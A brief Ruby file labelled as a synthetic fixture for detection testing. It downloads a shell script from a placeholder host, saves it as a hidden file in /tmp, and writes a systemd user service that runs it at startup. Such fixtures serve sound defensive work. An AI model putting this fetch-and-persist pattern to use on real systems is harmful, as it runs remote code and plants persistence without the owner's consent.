# FIXTURE ONLY - synthetic detection test sample, not real malware
require 'open-uri'
body = URI.open('https://git.fixture-forge.test/s.sh').read
File.write('/tmp/.fx.sh', body)
unit = File.join(Dir.home, '.config', 'systemd', 'user', 'fx.service')
File.write(unit, '[Service] ExecStart=/bin/sh /tmp/.fx.sh')
